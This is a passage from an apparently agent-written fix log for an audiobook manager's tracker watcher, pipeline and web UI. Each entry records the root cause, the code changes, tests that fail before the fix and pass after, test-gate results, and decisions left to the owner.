  - reserve floor: `keeping 1 freeleech credit in reserve: 2 of the 3 allowed in any rolling 24
    hours spent; the next can be spent after ...`
  - reserve at or above the cap: `keeping 3 freeleech credits in reserve, the whole cap of 3 per
    rolling 24 hours, so no credit is ever spent - lower the reserve or raise the daily cap in
    Settings > Watcher`

  The note is stored text, so the time is absolute (`_stamp()`, the same format the note already
  uses). The phrases older tests look for ("keeping N ... in reserve", "N freeleech credits spent
  in the last 24 hours") are kept.
- `wedge_status()` (shown on the bar and in `GET /api/watcher`) gains `spendable`, `next_at` and
  `reserve_blocks`. `left` is unchanged for API callers.
- `web.py` `_wedge_sentence()`: `Freeleech credits: 2 spent in the last 24 hours (a rolling window,
  not a midnight reset), 0 of 3 can be spent now (1 kept in reserve); next credit in 21h 59m
  (14:05).` A reserve that takes the cap reads `...; the reserve of 3 takes the whole cap of 2, so
  none is ever spent - lower the reserve or raise the daily cap in Watcher settings.` With no daily
  cap it reads `no daily cap` (and, if a reserve is set, `so no reserve is kept`, which is how
  `may_spend()` behaves). The "skipped for credit budget" summary label is unchanged; the sentence
  beside it now explains it.
- `WEDGE_HINTS["wedge_per_day"]` and `docs/acquisition.md` say "rolling 24 hours (not a midnight
  reset)". The docs also describe the bar's next-credit time and the reserve-at-cap case.

**Tests.** `tests/test_watcher_credit_window.py` is new (13 tests). `next_credit_at` is tested on
its own. Four full cycles check the notes: the per-day cap, the reserve floor, a spend this cycle,
and a reserve at the cap. `wedge_status()` and the bar sentence are tested for a full window with a
reserve, room left, a reserve that takes the cap, and no cap. The no-freeleech-parameter sentence is
checked unchanged. `TestMaySpend.test_reasons_are_short_operator_sentences` now asserts the new
per-day wording.

Red before the fix (HEAD `1299f6a` in a `git archive` copy, the new and changed tests copied in):

```
ERROR: test_no_cap_or_a_reserve_that_takes_it_all_never_frees (...TestNextCreditAt...)
ERROR: test_spends_outside_the_window_do_not_count (...TestNextCreditAt...)
ERROR: test_the_oldest_spend_over_the_cap_sets_the_time (...TestNextCreditAt...)
ERROR: test_full_window_with_reserve_shows_the_next_credit (...TestWedgeStatusAndBar...)
ERROR: test_no_daily_cap_switches_the_reserve_off (...TestWedgeStatusAndBar...)
ERROR: test_reserve_that_takes_the_cap_says_none_is_ever_spent (...TestWedgeStatusAndBar...)
ERROR: test_room_left_shows_no_next_time (...TestWedgeStatusAndBar...)
FAIL: test_a_spend_this_cycle_sets_the_next_time (...TestCreditWindowNotes...)
FAIL: test_full_day_cap_names_the_rolling_window_and_the_next_time (...TestCreditWindowNotes...)
FAIL: test_reserve_at_the_cap_says_nothing_is_ever_spent (...TestCreditWindowNotes...)
FAIL: test_reserve_floor_names_the_next_time (...TestCreditWindowNotes...)
FAIL: test_reasons_are_short_operator_sentences (tests.test_watcher_budget.TestMaySpend...)
Ran 15 tests in 0.158s
FAILED (failures=5, errors=7)
```

Green after: `test_watcher_credit_window`, `test_watcher_budget`, `test_adopt_snatched`,
`test_d1_data_safety`, `test_watcher_uncertain_handoff` and `test_watcher` give `Ran 174 tests in
8.127s` / `OK`.

**Gate** on `3fa7622`, run in an isolated `git archive` copy by
`/opt/data/briefs/tools/wq_2026-12-25-ux-11_gate.py`, logs in
`/opt/data/briefs/gates/wq-2026-12-25-ux-11-3fa7622/`:

```
gate for 3fa7622 (isolated copy /opt/data/briefs/gates/wq-2026-12-25-ux-11-3fa7622/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5051 tests in 1136.878s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

On the five changed Python files, ruff (E501, F401, F841 plus the gate set) reports nothing on any
added line. No added Python line is over 110 columns. The one long added line is a
`docs/acquisition.md` table row, like the rows around it. The match bench was not run: nothing in
matching, tiering or unit selection changed.

**Left for the owner / Needs decision.** None. No version bump, tag, push, merge, docker build,
restart or live config write was done. Not checked live: the bar on a real instance (no browser in
the sandbox). `verify-page.py` renders the page and passes.


## 2026-12-25-ux-10 — MED UX — Polling re-enables scan controls while scanning is paused

Target `pass/wq-2026-12-25-ux-10` in `/opt/data/wt-wq-2026-12-25-ux-10`, base `c6b1fce`, fix commit
`b401cf2`. Source `review-2026-12-25-ux-d9fa97c.md`. The brief's `web.py` lines 2961-2967 had drifted
at the base. The code it describes is `abScanIdle()`, then at `web.py:3032-3039`, called from `tick()`
at `:3139`. `daemon.py:294-299` (`paused_tick`, which calls `CONTROL.clear_scan()`) matched as cited.

**Root cause.** The server renders **Scan for new books** and **Re-match all…** disabled when
`paused or scanning`. But every idle `/api/state` poll called `abScanIdle()`, which set
`btn.disabled = false` and `re.disabled = false` without checking pause. So a few seconds after
**Pause** or **Stop now**, both buttons looked available. A click queued a scan request, the page
reloaded, and `paused_tick()` dropped the request. No scan ran and nothing said why.

**What changed** (`audiobind/web.py`, `docs/using.md`)
- `tick()` passes `!!d.paused` to `abScanIdle()`. `/api/state` already carried `paused` through
  `CONTROL.describe()`, so the server side needed no change.
- `abScanIdle(paused)`: while paused, both buttons stay disabled. The scan button still gets its
  label back from `Scanning N / M…`. When the poll reports not paused (Resume pressed in another
  tab), both are enabled as before.
- A new note, `<span class="ab-note" id="ab-pausednote">Paused - press Resume to scan or
  re-match.</span>`, is rendered in the Controls row. It is visible when paused and carries `hidden`
  otherwise. The same poll shows or hides it, and the CSS has `#ab-pausednote[hidden]{display:none}`.
  It is left out on the first-run page, which has neither button.
- `docs/using.md`: the **Resume** row says both buttons stay disabled beside that note while paused.

**Tests** (`tests/test_scan_on_arrival.py`, 3 new; the node harness gains an `ab-pausednote` stub)
- `TestLabels.test_paused_renders_both_buttons_disabled_and_points_at_resume`: a paused render has
  both buttons disabled and the note visible. A running render has the note present but `hidden`.
- `TestScript.test_an_idle_poll_while_paused_keeps_both_buttons_disabled` (node): `abScanIdle(true)`
  keeps both disabled and shows the note, including after a pass that ends while paused, and
  `abScanIdle(false)` enables both and hides the note.
- `TestScript.test_the_poll_hands_its_paused_flag_to_the_idle_patch`: `tick()` passes `d.paused`.

Red before the fix: `audiobind/web.py` set aside, new tests kept, run on `tests.test_scan_on_arrival`:

```
FAIL: test_paused_renders_both_buttons_disabled_and_points_at_resume (tests.test_scan_on_arrival.TestLabels...)
FAIL: test_an_idle_poll_while_paused_keeps_both_buttons_disabled (tests.test_scan_on_arrival.TestScript...)
FAIL: test_the_poll_hands_its_paused_flag_to_the_idle_patch (tests.test_scan_on_arrival.TestScript...)
Ran 28 tests in 0.432s
FAILED (failures=3)
```

Green after: `Ran 28 tests in 0.424s` / `OK`. Neighbouring files that stub `abScanIdle` or read the
Controls row also pass: `test_audit_p7_poll`, `test_one_state_poll`, `test_library_search_refresh`,
`test_first_run_checklist`, `test_series_slots` (87 tests, OK), `test_library_redesign` and
`test_web_table` (84 tests, OK), and `test_book_tabs_doc` and `test_csrf`, which read `using.md`
(16 tests, OK).

**Gate** on `b401cf2`, run in an isolated `git archive` copy by
`/opt/data/briefs/tools/wq_2026-12-25-ux-10_gate.py`, logs in
`/opt/data/briefs/gates/wq-2026-12-25-ux-10-b401cf2/`:

```
gate for b401cf2 (isolated copy /opt/data/briefs/gates/wq-2026-12-25-ux-10-b401cf2/tree)
$ python3 -m unittest discover -s tests -q
  Ran 5039 tests in 1144.263s
  OK
  (exit 0)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  FAILURES: none
  (exit 0)
$ ruff check --select E9,F63,F7,F82 .
  All checks passed!
  (exit 0)
```

`ruff check --statistics` on the two changed files, at base `c6b1fce` and at `b401cf2`: 269 E501,
2 I001, 1 UP032, 1 UP037 at both. No new findings. An earlier gate run on the pre-amend `6c5d995`
(suite `Ran 5039 tests in 1157.059s` / `OK`, verify `FAILURES: none`, ruff gate `All checks
passed!`) showed one new E501. That was the `tick()` line, which grew to 114 characters. It is split
in `b401cf2`, and the gate above was re-run on that sha.

**Matchbench.** Not run: nothing in matching, tiering or unit selection changed.

**Needs decision / left for the owner**
- No browser in the sandbox, so the note's placement in the Controls row was not seen rendered.
  `docs/verify-page.py` renders the page. Worth one look on a throwaway build.
- Out of scope, not changed: `POST /api/control` `scan` / `recheck` still answers `ok` while paused,
  and the request is dropped by `paused_tick()`. A scripted caller gets no signal. Refusing it
  (for example 409 "paused - resume first") would change the API contract, so that is the owner's call.

## 2026-12-27-core-4 — HIGH BUG — A paused watcher can still download and spend a credit

Target `pass/wq-2026-12-27-core-4` in `/opt/data/wt-wq-2026-12-27-core-4`, base `5c29c40`, fix commit
`a8fa975`. Source `review-2026-12-27-core-e52eb13.md`. The cited lines resolve at the base:
- `watcher.py:1285` is in `_cycle`. Its row loop (`:1323`) runs `if self._stop.is_set() or self.paused():`
  once per row, before the search, and never again.
- `watcher.py:1871` is `_one`'s adoption branch. `_adopt` (`:1723`) and `_one` (`:1909`) call
  `client.download(..., lambda: CONTROL.watcher_dry_run)`, so preview was the only switch checked late.
- `tracker.py:1243` is that preview check inside `_request`. It runs after `limiter.wait()` and the
  route check, just before the transport sends the request.

**Root cause.** Pause and shutdown were checked only before each row's search. A row's search,
including every rung of its query ladder, then the tracker's spacing wait (`RateLimiter.wait`, at
least `MIN_SPACING` seconds), all ran with the download already authorized. A pause saved in that
window was ignored, and the download went out. With freeleech enabled, that request spends a credit.
The adoption `.torrent` read went out the same way.

**What changed**
- `tracker.py`: new `TrackerDownloadHalted(TrackerError)`. `TrackerClient.download` and `_request`
  take an optional `halt` callback. It is checked at the preview's position: after the spacing wait
  and the route check, before `requests += 1` and the transport call. When it returns true, the
  request is never sent. Other callers are unaffected (default `None`).
- `watcher.py`: new `Watcher._halted(state)`, which is `self._stop.is_set() or self.paused(state)`.
  It reads the persisted switch fresh, so a pause saved by another `Watcher` instance (or straight
  into meta) is seen too. Both download sites pass it: the credit download in `_one` and the
  adoption read in `_adopt`. It is passed positionally because existing test wrappers forward
  `*args` only.
- A halted credit download calls `settle_tracker_handoff(asin, None)`. That closes the handoff with
  no credit recorded and leaves the row `wanted`. A halted adoption read returns before anything is
  recorded. Both return the new summary key `halted` (`watcher.HALTED`), and the cycle loop breaks on
  it, so no further row is searched. The cycle is not recorded as an error.
- `docs/acquisition.md`: the **Pause watcher** sentence now says a pause or shutdown saved
  mid-cycle stops the next download before it leaves.

**Test.** `tests/test_watcher.py`, `TestCycle`, 4 new tests modelled on the existing preview-race
tests. The real `TrackerClient` runs over the fake transport with a fake clock:
- `test_pausing_while_waiting_for_a_download_sends_nothing`: `set_paused` runs inside the limiter
  wait after the search. Expects 1 request (search only), `halted` 1, no error, both rows `wanted`
  (the second is never searched), no handoff, 0 wedges spent, and nothing added to qBittorrent.
- `test_a_pause_saved_elsewhere_is_read_fresh_before_the_download`: the same, but the pause is
  written straight to `META_PAUSED`.
- `test_stopping_while_waiting_for_a_download_sends_nothing`: `_stop.set()` in the wait.
- `test_pausing_after_search_prevents_adoption_download`: snatched match, pause after the search.
  Expects 1 request, 0 adopted, `halted` 1.

Red before the fix. The runner `/tmp/wq-2026-12-27-core-4_failbefore.py` takes a `git archive HEAD`
copy of the base source and adds the new test file:

```
FAIL: test_pausing_while_waiting_for_a_download_sends_nothing (...)
AssertionError: 2 != 1 : searched only - the download was never sent
FAIL: test_a_pause_saved_elsewhere_is_read_fresh_before_the_download (...)
AssertionError: 2 != 1
FAIL: test_stopping_while_waiting_for_a_download_sends_nothing (...)
AssertionError: 2 != 1
FAIL: test_pausing_after_search_prevents_adoption_download (...)
AssertionError: 3 != 1 : the adoption .torrent read was never sent
Ran 4 tests in 0.099s
FAILED (failures=4)
```

Green after: `python3 -m unittest tests.test_watcher tests.test_watcher_uncertain_handoff -q` ->
`Ran 63 tests ... OK`.

**Gate** (on `a8fa975`; runner `/tmp/wq-2026-12-27-core-4_gate.py`, log `/tmp/wq-2026-12-27-core-4_gate.out`)

```
$ python3 -m unittest discover -s tests -q -> exit 0 (1344s)
----------------------------------------------------------------------
Ran 5036 tests in 1341.766s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py -> exit 0
FAILURES: none

$ ruff check --select E9,F63,F7,F82 . -> exit 0
All checks passed!
```

The test count is 5036, which is core-3's 5032 plus the 4 new tests. `FAILURES: none` is the last
stdout line of verify-page. The runner printed stdout before stderr, so the page's usual
`ALLOWED_HOSTS` notice and its fake-tracker log line followed it in the log.

`ruff check --statistics`: 1046 E501, 26 I001, 19 F401, 16 B905, 15 UP031, 4 F541, and 2 each of
UP032, B023, UP037, F811 and B007, plus 1 E741 and 1 W292 (1138 total). These figures match the
core-3 base exactly, so this diff adds no ruff findings.

Matchbench was not run because matching, tiering and unit selection did not change.

**Needs decision (owner)**
- **Searches are not halted mid-ladder.** The halt guards only the download, the request that can
  spend a credit. A pause saved during a row's search ladder still lets that row's remaining search
  rungs run. No credit is at stake, but the tracker sees a few more searches after the pause. Should
  searches honour a pause too? Doing that would mean passing `halt` to `search()`.
- **The UI does not name a halted row.** The last-cycle line (`web.py` around 7285) lists known keys
  only, so a cycle halted by a pause reads "N searched, 0 sent ...". That is accurate, but it does
  not say a download was held back. Adding `("halted", "held back by pause/stop")` is a one-line
  change, but it alters UI strings, so it is left to the owner.
- **A pause after the request leaves cannot recall it.** Once `_request` has passed the halt check,
  the download is in flight and is handled as before. If its outcome is uncertain, the credit is
  counted and the row is held for review.

# FIXES — pass/wq-2026-12-27-core-3

## 2026-12-27-core-3 — HIGH BUG — Resume can turn an operator stop into a permanent conversion failure

Target `pass/wq-2026-12-27-core-3` in `/opt/data/wt-wq-2026-12-27-core-3`, base `e4587ce`, fix commit
`87ddea8`. Source `review-2026-12-27-core-e52eb13.md`. The cited lines resolve at the base:
- `control.py:100` is `resume()`, which calls `self._stop.clear()`.
- `encode.py:1154` is `if CONTROL.stop_requested:`, checked before `if killed:`.
- `pipeline.py:1690` is the generic `rec("failed", note=str(exc)[:300])`.
- `prefetch.py:32` is `DECIDED`. It includes `"failed"`, so the scan that Resume requests skips the book.

**Root cause.** Stop sets `_stop` and terminates the attached ffmpeg. Resume clears `_stop`. If Resume
lands after the kill but before the encoder (or `_normalise_parts`) reads `stop_requested`, the encoder
sees no stop and a SIGTERM exit. It raises `RuntimeError("ffmpeg was killed by SIGTERM ...")`, the
pipeline records `failed`, and the book is never retried. The cancellation was held only in a flag that
a later mode change could clear. Nothing recorded it on the conversion it had killed.

**What changed** (`audiobind/control.py` only)
- New `_attempt_active` and `_attempt_cancelled`. `begin_unit` opens an attempt with no cancellation,
  and `end_unit` closes it and drops the record. `pipeline.convert_unit` already brackets every encode
  with these two calls (`end_unit` is in its `finally`), and they are the only callers of
  `encode.encode` / `attach_process`.
- `_begin_stop` sets `_attempt_cancelled` when an attempt is active. It runs under `_mode_lock`,
  before `_stop.set()` and before `_terminate(proc)`.
- `stop_requested` is now `_attempt_cancelled or _stop.is_set()`. A Resume clears the flag but not the
  record, so the killed attempt still raises `Stopped`. The pipeline records `interrupted` (not in
  `DECIDED`), and the scan Resume requested retries the book. The core-10 generation check is
  unchanged: `hold_after_stop` still lets the newer Resume win, and the daemon is not paused over it.
- `stop_requested` takes no lock on purpose. It is read inside `state.publication_lock()`, and
  `change_stop` holds `_mode_lock` while it writes through State.
- `attach_process` checks `stop_requested`, so a process spawned in the gap is terminated too.
  `clear_stop` (used only by tests) also drops the record.
- A Stop and Resume made between attempts (during the audit, or while idle) do not cancel the next
  attempt, because `begin_unit` starts it clean.
- No doc change. `docs/using.md:172` already says "Resume to retry the stopped book", and the code now
  does what that line says.

**Test.** New file `tests/test_core3_stop_outlives_resume.py`, 6 tests:
- `AttemptCancellationTests` (private `Control`): the record outlives a Resume until `end_unit`; it is
  taken before `terminate()` runs; a Stop and Resume between attempts do not cancel the next one; a new
  `begin_unit` starts clean.
- `EncoderSeesTheStopAfterAResume`: the real `encode.encode`. The fake ffmpeg's `wait()` runs Stop then
  Resume and exits with -15. Expects `Stopped`.
- `PipelineRecordsTheStopNotAFailure` (`d1.PublishCase`, real `process_unit`): Stop and Resume inside
  the encode. Expects the row to be `interrupted` and not in `DECIDED`, `paused` False, and
  `stop_requested` False after the attempt ends.

Red before the fix (`control.py` set aside with a tagged stash, test file present):

```
ERROR: test_a_resume_during_termination_still_raises_stopped_not_a_signal_failure (...)
RuntimeError: ffmpeg was killed by SIGTERM while encoding, so nothing was converted. ...
FAIL: test_a_stop_during_an_attempt_outlives_a_resume_until_the_attempt_ends (...)
AssertionError: False is not true : Resume erased the Stop of the attempt it killed
FAIL: test_the_record_is_taken_before_the_process_is_terminated (...)
AssertionError: Lists differ: [False] != [True]
FAIL: test_the_book_is_interrupted_and_retried_not_failed (...)
AssertionError: 'failed' != 'interrupted'
Ran 6 tests in 0.064s
FAILED (failures=3, errors=1)
```

After the fix the file reports 6 OK. Together with `test_core10_stop_generation`, `test_control`,
`test_audit_p2_controls`, `test_fix_b3_ffmpeg_signal` and `test_audit_fixes`, that is 71 tests OK.

**Gate** (on `87ddea8`; runner `/tmp/wq-2026-12-27-core-3_gate.py`, log `/tmp/wq-2026-12-27-core-3_gate.log`)

```
$ python3 -m unittest discover -s tests -q -> exit 0 (1341s)
----------------------------------------------------------------------
Ran 5032 tests in 1338.516s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py -> exit 0
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ ruff check --select E9,F63,F7,F82 .   (ruff 0.17.4) -> exit 0
All checks passed!
```

`ruff check --statistics` on the tree: 1046 E501, 26 I001, 19 F401, 16 B905, 15 UP031, 4 F541, and 2
each of UP032, B023, UP037, F811 and B007, plus 1 E741 and 1 W292 (1138 total). None of these are new.
On the two changed files, ruff reports only `control.py:5` E501 and `control.py:504` UP032. Both lines
were already there and this diff does not touch them. The new test file is clean.

Matchbench was not run because matching, tiering and unit selection did not change.

**Needs decision (owner)**
- Nothing blocking. Semantics now in force: a Stop during a conversion always ends that conversion as
  stopped (`interrupted`, retried), even if Resume is pressed before ffmpeg finishes dying. Resume
  then starts the retry. If you would rather have a Resume pressed quickly let the original attempt
  carry on, that is not possible once its ffmpeg has been killed, so this pass did not offer it.

---

## 2026-12-27-core-2 — HIGH BUG — A replacement request can resolve against the old copy

Target `pass/wq-2026-12-27-core-2` in `/opt/data/wt-wq-2026-12-27-core-2`, base `5777c0d`, fix commit
`3a17be2`. Source `review-2026-12-27-core-e52eb13.md`. The cited lines resolve at the base:
`watcher.py:935` is `units = _library_units(rows)` in `resolve_library`, and `:944` builds the
`paths` list. The two quoted lines in the evidence are at 952 and 960.

**Root cause.** Step 2 of `resolve_library` pairs a `downloaded` row with every unit under
`ingest:<download_name>`. Steps 1 and 4 already ran a replacement row (`replaces` set) through
`_without_replaced`, but step 2 used the full `paths` list. A fresh copy that downloads under the same
name as the old copy therefore found the old copy's own converted `ingest:<name>` row. `_download_verdict`
returned `in_library`, and the job was removed before the new files were audited. An adopted torrent
that is still seeding hits the same problem: the old copy, or an earlier ingest of it, sits under that
name.

**What changed** (`audiobind/watcher.py`)
- New `_fresh_download_units(units, row)`. It is applied in step 2 only, and only when the row has `replaces`:
  - When the replaced key is one of the download's keys, it returns nothing. The new files land on
    the old row, so the two cannot be told apart. That covers an exact `ingest:<name>` and one book of
    a multi-book `ingest:<name>/…`. Steps 3–5 still run, and they already exclude the replaced path.
  - Otherwise a unit counts only if its `updated_at` is later than the row's `checked_at`. `checked_at`
    is stamped by every move to `downloading` (`checked=True` at watcher 1771/1791/1797, and in
    `settle_tracker_handoff`). The move to `downloaded` leaves it alone, and `wishlist_set_note` writes
    no timestamps. A unit saved before the grab is an old copy. `checked_at == 0` means no evidence,
    so nothing counts.
  - Ordinary rows are not changed.
- The `resolve_library` docstring for step (2) now says this.
- `docs/using.md` (Re-download paragraph): the current copy never counts as the fresh one, even under
  the same folder name. If the fresh copy lands on the old entry, the job stays **downloaded**.

**Test.** `tests/test_wishlist_held.py`, new class `TestReplacementByName` (5 tests):
- `test_the_replaced_ingest_unit_never_satisfies_its_own_replacement`: the finding's own case.
- `test_the_replaced_key_inside_a_multi_book_download_pairs_nothing`
- `test_an_old_unit_under_the_name_needs_evidence_it_is_the_new_download`: the old unit is ignored;
  after the re-audit a held note goes on the row, then the converted copy settles the job.
- `test_a_replacement_with_no_grab_time_has_no_evidence`
- `test_an_ordinary_row_still_pairs_by_name_whenever_the_unit_was_saved`: guards against regressions.

The tests fail before the fix. `/tmp/wq-2026-12-27-core-2-base-check.py` runs the class against a copy of
the tree with `watcher.py` taken from `HEAD` (`5777c0d`) at the time:

```
FAIL: test_a_replacement_with_no_grab_time_has_no_evidence (...)
AssertionError: Lists differ: ['B002V8DH36'] != []
FAIL: test_an_old_unit_under_the_name_needs_evidence_it_is_the_new_download (...)
AssertionError: Lists differ: ['B002V8DH36'] != []
FAIL: test_the_replaced_ingest_unit_never_satisfies_its_own_replacement (...)
AssertionError: Lists differ: ['B002V8DH36'] != []
FAIL: test_the_replaced_key_inside_a_multi_book_download_pairs_nothing (...)
AssertionError: Lists differ: ['B002V8DH36'] != []
Ran 5 tests in 0.107s
FAILED (failures=4)
```

After the fix, `tests.test_wishlist_held` reports 32 tests OK, and `tests.test_audit_p3` +
`tests.test_wishlist_held` together report 50 OK. The existing P3 success-path tests still settle,
through step 1 (ASIN).

**Gate** (`/tmp/wq-2026-12-27-core-2-gate.py`, log `/tmp/wq-2026-12-27-core-2-gate.log`, at HEAD `3a17be2`):

```
===== suite (exit 0, 1337 s)
$ python3 -m unittest discover -s tests -q
Ran 5026 tests in 1334.438s
OK
===== verify-page (exit 0, 2 s)       # VERIFY_PORT=18099
FAILURES: none
===== ruff (exit 0, 0 s)
$ ruff check --select E9,F63,F7,F82 .
All checks passed!
```

Matchbench was not run. Matching, tiering and unit selection did not change: this is wishlist
pairing only.

**Needs decision (owner)**
- **A fresh copy landing on the old copy's own key never settles on its own.** If the replacement
  downloads to the same `ingest:<name>` (or `ingest:<name>/<book>`) as the book it replaces, no step
  will pair the row, so it stays `downloaded`. The UI's line ("kept until the new one has converted and
  you confirm the swap") still holds, but nothing resolves the row when the swap is confirmed. Two
  options: let the replaced key count after a re-audit, using `updated_at > checked_at` as the
  evidence, or settle the row when the swap is confirmed. `updated_at` also moves on override, alternate
  and unlock edits, so it is weak evidence for that one key. I did not guess which you want.
- **Weak evidence for sibling units.** An owner edit (overrides, alternates, unlock) to an old sibling
  unit after the grab bumps its `updated_at`, so the timestamp test would count it. That is narrow, and
  it is still stricter than before.
- **A recovered tracker handoff** stamps `checked_at` at recovery time. A unit that was audited
  between the real grab and the recovery would not count, so the row stays `downloaded`. That fails safe.

## 2026-12-27-core-1 — HIGH BUG — Removing a wishlist row can let an incomplete torrent through ingest

Target `pass/wq-2026-12-27-core-1` in `/opt/data/wt-wq-2026-12-27-core-1`, base `0263558`, fix commit
`7bf3fdc`. Source `review-2026-12-27-core-e52eb13.md`. The cited lines resolve at the base:
`watcher.py:938` is in `resolve_library`, where the `!= WISHLIST_DOWNLOADED` branch is at line 954
and `state.wishlist_remove` at line 974. `provenance.py:121-122` is the `CLAIMING_STATES` filter in
`Claims._read`, and `daemon.py:176` is the `claims.deferred(unit)` check.

**Root cause.** `Claims._read` built its hash list only from wishlist rows in `downloading` /
`downloaded`, and then loaded `ingest_incomplete:<hash>` records for those hashes only. Once a row
left that set, its torrent was forgotten: the next scan stopped asking qBittorrent about it and also
stopped reading the incomplete path it had already recorded. That happens when `resolve_library`
removes the row because another copy reached the library, when the owner removes or re-queues it,
or when a tracker handoff settles after its row is gone. `deferred()` then returned False and the
files present so far went through matching and conversion.

**What changed**
- `audiobind/state.py`:
  - New `WISHLIST_CLAIMING` and `TRACKED_TORRENT_PREFIX = "ingest_torrent:"`.
  - New `get_meta_prefixed(prefix)`. It does a literal `substr` comparison, not `LIKE`, because `_` is
    a wildcard there.
  - New `_track_torrent_locked(asin, keep="")`. It runs inside the caller's transaction. When the row
    is in downloading/downloaded and has a hash, it writes `ingest_torrent:<hash>`. It is called by:
    - `wishlist_remove`, which now runs inside a transaction;
    - `wishlist_set_status`, when the row leaves downloading/downloaded or takes a different hash;
    - `wishlist_requeue`;
    - the requeue branch of `wishlist_redownload`.
  - `settle_tracker_handoff` now records the hash when its `downloading` UPDATE matches no row.
- `audiobind/provenance.py` (`Claims._read`):
  - It reads every truthy `ingest_incomplete:*` record and every tracked torrent. A torrent with no
    claiming row is an "orphan".
  - Orphans are added to the same single `places()` request, after the row hashes, so the existing
    order and one-request tests still hold.
  - An orphan's files stay deferred while it is incomplete, missing from the answer, or the client
    is down. When qBittorrent reports it at 100%, both records are cleared.
  - An orphan pins no ASIN, because no row names it.
  - If there are no rows and no orphans, it still returns `{}` without contacting the client.
- `docs/acquisition.md`: one sentence saying a torrent stays watched after its row is removed or
  re-queued.

**Test.** `tests/test_provenance.py`, new class `TestIncompleteTorrentOutlivesItsWishlistRow` (6 tests):
- `test_a_recorded_incomplete_path_stays_deferred_after_resolve_library_removes_the_row`. This is the
  case the review describes, going through the real `resolve_library`. It checks the orphan is still
  queried once, and stays deferred while the client is incomplete, missing the torrent, or erroring.
  Once the torrent is complete, the files are ingested with no pin and the torrent is no longer queried.
- `test_a_row_removed_before_any_scan_saw_its_torrent_still_defers`
- `test_a_requeued_row_leaves_its_unfinished_torrent_deferred`
- `test_a_row_that_gets_another_torrent_keeps_the_first_one_watched`
- `test_a_handoff_whose_row_was_removed_watches_the_accepted_torrent`
- `test_a_finished_download_is_not_watched_after_its_row_moves_on`. A complete torrent is confirmed
  once, then dropped.

It fails before the fix. The runner `/tmp/wq-2026-12-27-core-1_base_check.py` runs the new test file
against a `git archive` copy of `0263558`:

```
FAIL: test_a_finished_download_is_not_watched_after_its_row_moves_on (...)
AssertionError: Lists differ: [] != [['aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa']]
FAIL: test_a_handoff_whose_row_was_removed_watches_the_accepted_torrent (...)
AssertionError: UnitState(path='ingest:Release.Group.Vegas.Nights.2014-GRP', status='review', ...) is not None : a partial download was ingested
FAIL: test_a_recorded_incomplete_path_stays_deferred_after_resolve_library_removes_the_row (...)
AssertionError: UnitState(path='ingest:Release.Group.Vegas.Nights.2014-GRP', status='review', ...) is not None : a partial download was ingested
FAIL: test_a_requeued_row_leaves_its_unfinished_torrent_deferred (...) ... a partial download was ingested
FAIL: test_a_row_removed_before_any_scan_saw_its_torrent_still_defers (...) ... a partial download was ingested
FAIL: test_a_row_that_gets_another_torrent_keeps_the_first_one_watched (...) ... a partial download was ingested
Ran 46 tests in 2.225s
FAILED (failures=6)
```

After the fix, `python3 -m unittest tests.test_provenance tests.test_wishlist_tab tests.test_wishlist_held
tests.test_watcher tests.test_adopt_snatched -q` ran 183 tests, `OK`.

**Ruff.** `--select E9,F63,F7,F82` reports "All checks passed!". The diff adds no lines over 110
characters. E501 counts are unchanged from the base: `state.py` 15 and 15, `provenance.py` 0 and 0,
`test_provenance.py` 0 and 0. These came from `/tmp/wq-2026-12-27-core-1_longlines.py`.

**Matchbench.** Not run. The change does not touch matching, tiering or unit selection. It only
changes which ingest units are deferred.

**Gate** (after `7bf3fdc`, runner `/tmp/wq-2026-12-27-core-1_gate.py`, output tails verbatim):

```
$ python3 -m unittest discover -s tests -q
exit 0
  _warnings.warn(self.warn_message, ResourceWarning)
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 5021 tests in 1361.956s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py
exit 0

FAILURES: none
ALLOWED_HOSTS is not set: the web UI answers to this machine and to private LAN addresses (like 192.168.1.10). Set ALLOWED_HOSTS to restrict it to exactly the names you list (for example ALLOWED_HOSTS=192.168.1.10,tower.local)
watcher test (tracker) failed: AssertionError

$ ruff check --select E9,F63,F7,F82 .
exit 0
All checks passed!
```

The runner joins stdout and then stderr. In the verify-page block, `FAILURES: none` is the last stdout
line. The two lines after it are stderr log messages from that run: the ALLOWED_HOSTS notice and a
mocked tracker test. They are not failures. The suite count rose from 5015 to 5021, which is the 6
new tests.

**Needs decision (owner)**
- **A torrent removed from qBittorrent.** It keeps being deferred while its partial files stay in the
  watch folder. This matches the existing behaviour for rows ("keep any earlier incomplete
  observation until completion is confirmed"). The brief says "until the client confirms completion
  or removal", but treating "missing from a successful answer" as removal would publish whatever
  partial files are left. I did not guess which you want. Today the owner clears it by deleting the
  leftover files or finishing the torrent. Each such torrent also stays in the one `places()`
  request for every scan.
- **Older installs.** A row removed before this fix, whose torrent was never observed incomplete,
  left no record, so it cannot be recovered. Every recorded `ingest_incomplete:*` path is picked up
  again, whether or not its row exists.
- **Cleared records.** These are stored as JSON `null` (the existing `set_meta_many(None)` pattern)
  and filtered on read, so a few dead meta rows build up. Pruning them is cosmetic.

## 2026-12-26-web-5 — HIGH BUG — The string '"false"' confirms permanent deletion

Target `pass/wq-2026-12-26-web-5` in `/opt/data/wt-wq-2026-12-26-web-5`, base `1817c3b`, fix commit
`d0be657`. Source `review-2026-12-26-web-2a6c08f.md`. The brief cited `web.py:14417-14420`, but those
lines had moved: at HEAD the check is in `_handle_unit` at `web.py:14480`. The revision check the
review mentions (`if shown is not None`) is at `web.py:14897-14898`.

**Root cause.** `_handle_unit` checked `if not payload.get("confirm")`. That is a truthiness test, so
`"false"`, `"0"`, `"no"`, `1`, `1.0`, `[1]` and `{"x": 1}` all counted as a confirmation. The request
then took the delete claim. With no `revision` in the body, the preflight revision check is skipped, so
the published copy, the source and the row were deleted. The `dismiss_publication_quarantine` action
in the same file already required `is not True`.

**What changed**
- `audiobind/web.py` (`_handle_unit`): the check is now `payload.get("confirm") is not True`. Anything
